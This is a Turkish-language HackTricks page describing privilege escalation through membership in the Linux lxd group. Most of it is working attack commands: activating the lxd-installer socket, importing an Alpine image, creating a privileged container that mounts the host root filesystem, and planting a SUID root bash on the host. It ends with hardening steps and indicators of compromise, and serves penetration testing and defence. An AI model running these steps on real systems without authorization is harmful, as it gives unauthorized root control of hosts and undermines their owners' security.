# <span class="translation-source-anchor" id="lxdlxc-group---privilege-escalation"></span>lxd/lxc Grubu - Yetki yükseltme

{{#include ../../../banners/hacktricks-training.md}}

Ana makinenin LXD yönetim grubuna (genellikle _**lxd**_) üyelik, arka plan hizmetinin tam denetimini sağlayarak root yetkisine giden bir yol sunabilir.<sup>[[1]](#references)</sup> Bu, şu konularda açıklanan aynı güven sınırı sorunudur: [çalışma zamanı denetim soketleri](../../containers-namespaces/container-security/runtime-api-and-daemon-exposure.md) ve [yazılabilir ana makine bağlama noktaları](../../containers-namespaces/container-security/sensitive-host-mounts.md): geçerli işlem henüz bir kapsayıcının içinde olmasa bile yönetim API'sine erişim yeterli olabilir.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="ubuntu-lxd-installer-socket-activation"></span>Ubuntu `lxd-installer` soket etkinleştirmesi

LXD snap'i yüklü değil diye `lxd` üyeliğinin zararsız olduğunu varsaymayın. Ubuntu Server 24.04 ve sonraki sürümlerde, önceden yüklenmiş `lxd-installer` paketi `/run/lxd-installer.socket` dosyasını `root:lxd` sahipliğinde ve `0660` izinleriyle kullanıma sunar. Bir bağlantı, LXD snap'ini sudo parolası veya polkit yetkilendirmesi olmadan yükleyen `lxd-installer@.service` hizmetini root olarak etkinleştirir; bazı sarmalayıcı sürümleri, standart girdi bir TTY olmadığında onay istemini de atlar.<sup>[[10]](#references)[[11]](#references)</sup>

Hesap üyeliğini ve soketle etkinleştirilen hizmeti inceleyin:<sup>[[10]](#references)[[11]](#references)</sup>

```bash
id -nG
getent group lxd
stat -c '%A %U:%G %n' /run/lxd-installer.socket
systemctl cat lxd-installer.socket lxd-installer@.service
```

`lxd` grubunda yetkili bir kullanıcı, yükleyiciyi normal `lxc` sarmalayıcısı üzerinden veya doğrudan sokete bağlanarak etkinleştirebilir. İkinci yöntem, gerçek yetkilendirme sınırının sarmalayıcı istemi değil Unix soketi ACL'si olduğunu gösterir:<sup>[[10]](#references)[[11]](#references)</sup>

```bash
python3 -c 'import socket; s=socket.socket(socket.AF_UNIX); s.connect("/run/lxd-installer.socket"); s.send(b"x"); s.recv(1)'
lxc version
```

Arka plan hizmeti kullanılabilir olduğunda, aşağıdaki ayrıcalıklı kapsayıcı teknikleriyle devam edin.<sup>[[10]](#references)[[11]](#references)</sup>

## <span class="translation-source-anchor" id="exploiting-without-internet"></span>İnternet olmadan istismar

### <span class="translation-source-anchor" id="method-1"></span>Yöntem 1

LXD ile kullanmak üzere güvenilir bir depodan Alpine imajı indirebilirsiniz.
Canonical'ın LXD imaj sunucusu günlük derlemeler yayımlar: [https://images.lxd.canonical.com/images/alpine/3.18/amd64/default/](https://images.lxd.canonical.com/images/alpine/3.18/amd64/default/)
En yeni derlemeden (dizin adı tarihtir) hem **lxd.tar.xz** hem de **rootfs.squashfs** dosyalarını indirmeniz yeterlidir.<sup>[[8]](#references)</sup>

Alternatif olarak, [proje talimatlarını](https://github.com/lxc/distrobuilder) izleyerek makinenize distrobuilder kurabilirsiniz.<sup>[[4]](#references)[[5]](#references)[[6]](#references)</sup>

```bash
# Install requirements
sudo apt update
sudo apt install -y golang-go gcc debootstrap rsync gpg squashfs-tools git make build-essential libwin-hivex-perl wimtools genisoimage    

# Clone repo
mkdir -p $HOME/go/src/github.com/lxc/
cd $HOME/go/src/github.com/lxc/
git clone https://github.com/lxc/distrobuilder

# Make distrobuilder
cd ./distrobuilder
make

# Prepare the creation of alpine
mkdir -p $HOME/ContainerImages/alpine/
cd $HOME/ContainerImages/alpine/
wget https://raw.githubusercontent.com/lxc/lxc-ci/master/images/alpine.yaml

# Create the container - Beware of architecture while compiling locally.
sudo $HOME/go/bin/distrobuilder build-incus alpine.yaml -o image.release=3.18 -o image.architecture=x86_64
```

**incus.tar.xz** dosyasını (Canonical imaj sunucusundan indirdiyseniz **lxd.tar.xz** dosyasını) ve **rootfs.squashfs** dosyasını yükleyin, ardından imajı içe aktarın ve bir kapsayıcı oluşturun.<sup>[[2]](#references)[[3]](#references)[[5]](#references)[[8]](#references)[[9]](#references)</sup>

```bash
lxc image import lxd.tar.xz rootfs.squashfs --alias alpine

# Check the image is there
lxc image list

# Create the container
lxc init alpine privesc -c security.privileged=true

# List containers
lxc list

lxc config device add privesc host-root disk source=/ path=/mnt/root recursive=true
```

> [!CAUTION]
> Bu hatayla karşılaşırsanız _**Hata: Depolama havuzu bulunamadı. Lütfen yeni bir depolama havuzu oluşturun**_\
> **`lxd init`** komutunu çalıştırın, varsayılan bir depolama havuzu kurun, ardından önceki komut grubunu **tekrarlayın** .<sup>[[2]](#references)</sup>

Son olarak, kapsayıcıyı başlatın ve ana makinenin dosya sisteminde root kabuğu açın:<sup>[[1]](#references)[[2]](#references)</sup>

```bash
lxc start privesc
lxc exec privesc /bin/sh
[email protected]:~# cd /mnt/root #Here is where the filesystem is mounted
```

Bu ayrıcalıklı örnekte UID 0 yeniden eşlenmediğinden, bağlanmış ana makine kök dizini üzerinden ana makineye ait SUID yükü oluşturabilir. Böylece operatörün kapsayıcı kabuğunda kalması yerine kapsayıcıdan ana makineye geçiş tamamlanır:<sup>[[10]](#references)[[11]](#references)</sup>

```bash
# From the host, write the payload through the privileged container
lxc exec privesc -- /bin/sh -c 'cp /mnt/root/bin/bash /mnt/root/rootbash && chmod 4755 /mnt/root/rootbash'

# Execute on the host; -p prevents bash from dropping the SUID-derived EUID
/rootbash -p
id
```

Yükü SUID özelliğini destekleyen bir dosya sistemine yerleştirin. Ayrı bir `/tmp` genellikle `nosuid` seçeneğiyle bağlanır ve ana makinenin `/` dizininin özyinelemesiz bağlaması altında görünmeyebilir; bu nedenle bu kanıt için ana makinenin kök dosya sistemindeki `/rootbash` gibi bir yol daha güvenilirdir.<sup>[[10]](#references)[[11]](#references)</sup>

### <span class="translation-source-anchor" id="method-2"></span>Yöntem 2

Bir Alpine imajı oluşturup `security.privileged=true` bayrağıyla başlatın; bu, kapsayıcıdaki root'u ana makinedeki root'a eşler. Ardından `/` dizinini bağlamak, ana makinenin dosya sistemini kapsayıcı içinden erişilebilir kılar.<sup>[[1]](#references)[[7]](#references)[[9]](#references)</sup>

```bash
# build a simple alpine image
git clone https://github.com/saghul/lxd-alpine-builder
cd lxd-alpine-builder
sed -i 's,yaml_path="latest-stable/releases/$apk_arch/latest-releases.yaml",yaml_path="v3.8/releases/$apk_arch/latest-releases.yaml",' build-alpine
sudo ./build-alpine -a i686

# import the image
lxc image import ./alpine*.tar.gz --alias myimage # It's important doing this from YOUR HOME directory on the victim machine, or it might fail.

# before running the image, start and configure the lxd storage pool as default
lxd init

# run the image
lxc init myimage mycontainer -c security.privileged=true

# mount the /root into the image
lxc config device add mycontainer mydevice disk source=/ path=/mnt/root recursive=true
```

## <span class="translation-source-anchor" id="host-wide-apparmor-side-effect"></span>Ana makine genelinde AppArmor yan etkisi

LXD snap’ini başlatmak ayrıca `/run/sysctl.d/zz-lxd.conf` dosyasına yazabilir ve hem `kernel.apparmor_restrict_unprivileged_userns` hem de `kernel.apparmor_restrict_unprivileged_unconfined` değerini `0` olarak ayarlayabilir. Bu, Ubuntu’nun ayrıcalıksız kullanıcı ad alanlarına yönelik kısıtlamalarını tüm yerel kullanıcılar için zayıflatır. Bu nedenle ana makineyi değerlendirirken LXD’yi etkinleştirmeden önceki ve sonraki değerleri kaydedin.<sup>[[10]](#references)[[11]](#references)</sup>

```bash
cat /run/sysctl.d/zz-lxd.conf 2>/dev/null
sysctl kernel.apparmor_restrict_unprivileged_userns \
       kernel.apparmor_restrict_unprivileged_unconfined
```

## <span class="translation-source-anchor" id="audit-and-hardening"></span>Denetim ve sağlamlaştırma

`lxd` üyeliğini root yetkisi verilmiş gibi değerlendirin. Gereksiz bir üyeyi kaldırmak, yeni oturum açma oturumlarında etkili olur; `lxd-installer` paketini kaldırmak veya soketini maskelemek yalnızca isteğe bağlı kurulum yolunu devre dışı bırakır ve kurulu bir LXD arka plan yordamına zaten erişebilen bir kullanıcıyı **kısıtlamaz** .<sup>[[10]](#references)[[11]](#references)</sup>

```bash
getent group lxd
sudo gpasswd -d <user> lxd

# Only if on-demand LXD installation is not required
sudo systemctl mask --now lxd-installer.socket
# or: sudo apt purge lxd-installer
```

Ele geçirilme göstergeleri arasında `security.privileged=true` değerine sahip LXD örnekleri, `source` değeri `/` olan disk aygıtları, beklenmeyen `/run/lxd-installer.socket` bağlantıları, yeni SUID dosyaları ve yukarıdaki AppArmor sysctl değerlerinin `1`’den `0`’a geçmesi bulunur.<sup>[[10]](#references)[[11]](#references)</sup>

```bash
lxc list
lxc config show <instance> --expanded
find / -xdev -type f -perm -4000 2>/dev/null
```

## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [LXD güvenliği nasıl sağlamlaştırılır](https://canonical.com/lxd/docs/latest/howto/security_harden/)
- [2] [LXD kapsayıcıları ve sanal makineler](https://ubuntu.com/server/docs/how-to/virtualisation/lxd/)
- [3] [Görüntüleri kopyalama ve içe aktarma](https://canonical.com/lxd/docs/latest/howto/images_copy/)
- [4] [distrobuilder](https://github.com/lxc/distrobuilder)
- [5] [distrobuilder ile görüntüler nasıl oluşturulur](https://github.com/lxc/distrobuilder/blob/main/doc/howto/build.md)
- [6] [Alpine görüntü tanımı](https://raw.githubusercontent.com/lxc/lxc-ci/master/images/alpine.yaml)
- [7] [lxd-alpine-builder derleme betiği](https://raw.githubusercontent.com/saghul/lxd-alpine-builder/master/build-alpine)
- [8] [LXD görüntü sunucusu](https://images.lxd.canonical.com/)
- [9] [Tür: disk](https://canonical.com/lxd/docs/latest/reference/devices_disk/)
- [10] [STAR Labs LXD grubu ayrıcalık yükseltme raporu ve kavram kanıtı](https://github.com/star-sg/lxd-group-privesc-report)
- [11] [Yeni şişede eski şarap: On yıllık LXD grubu root erişimi yeniden etkinleştirildi](https://starlabs.sg/blog/2026/06-old-wine-in-a-new-bottle-a-decade-old-lxd-group-root-re-armed)

{{#include ../../../banners/hacktricks-training.md}}
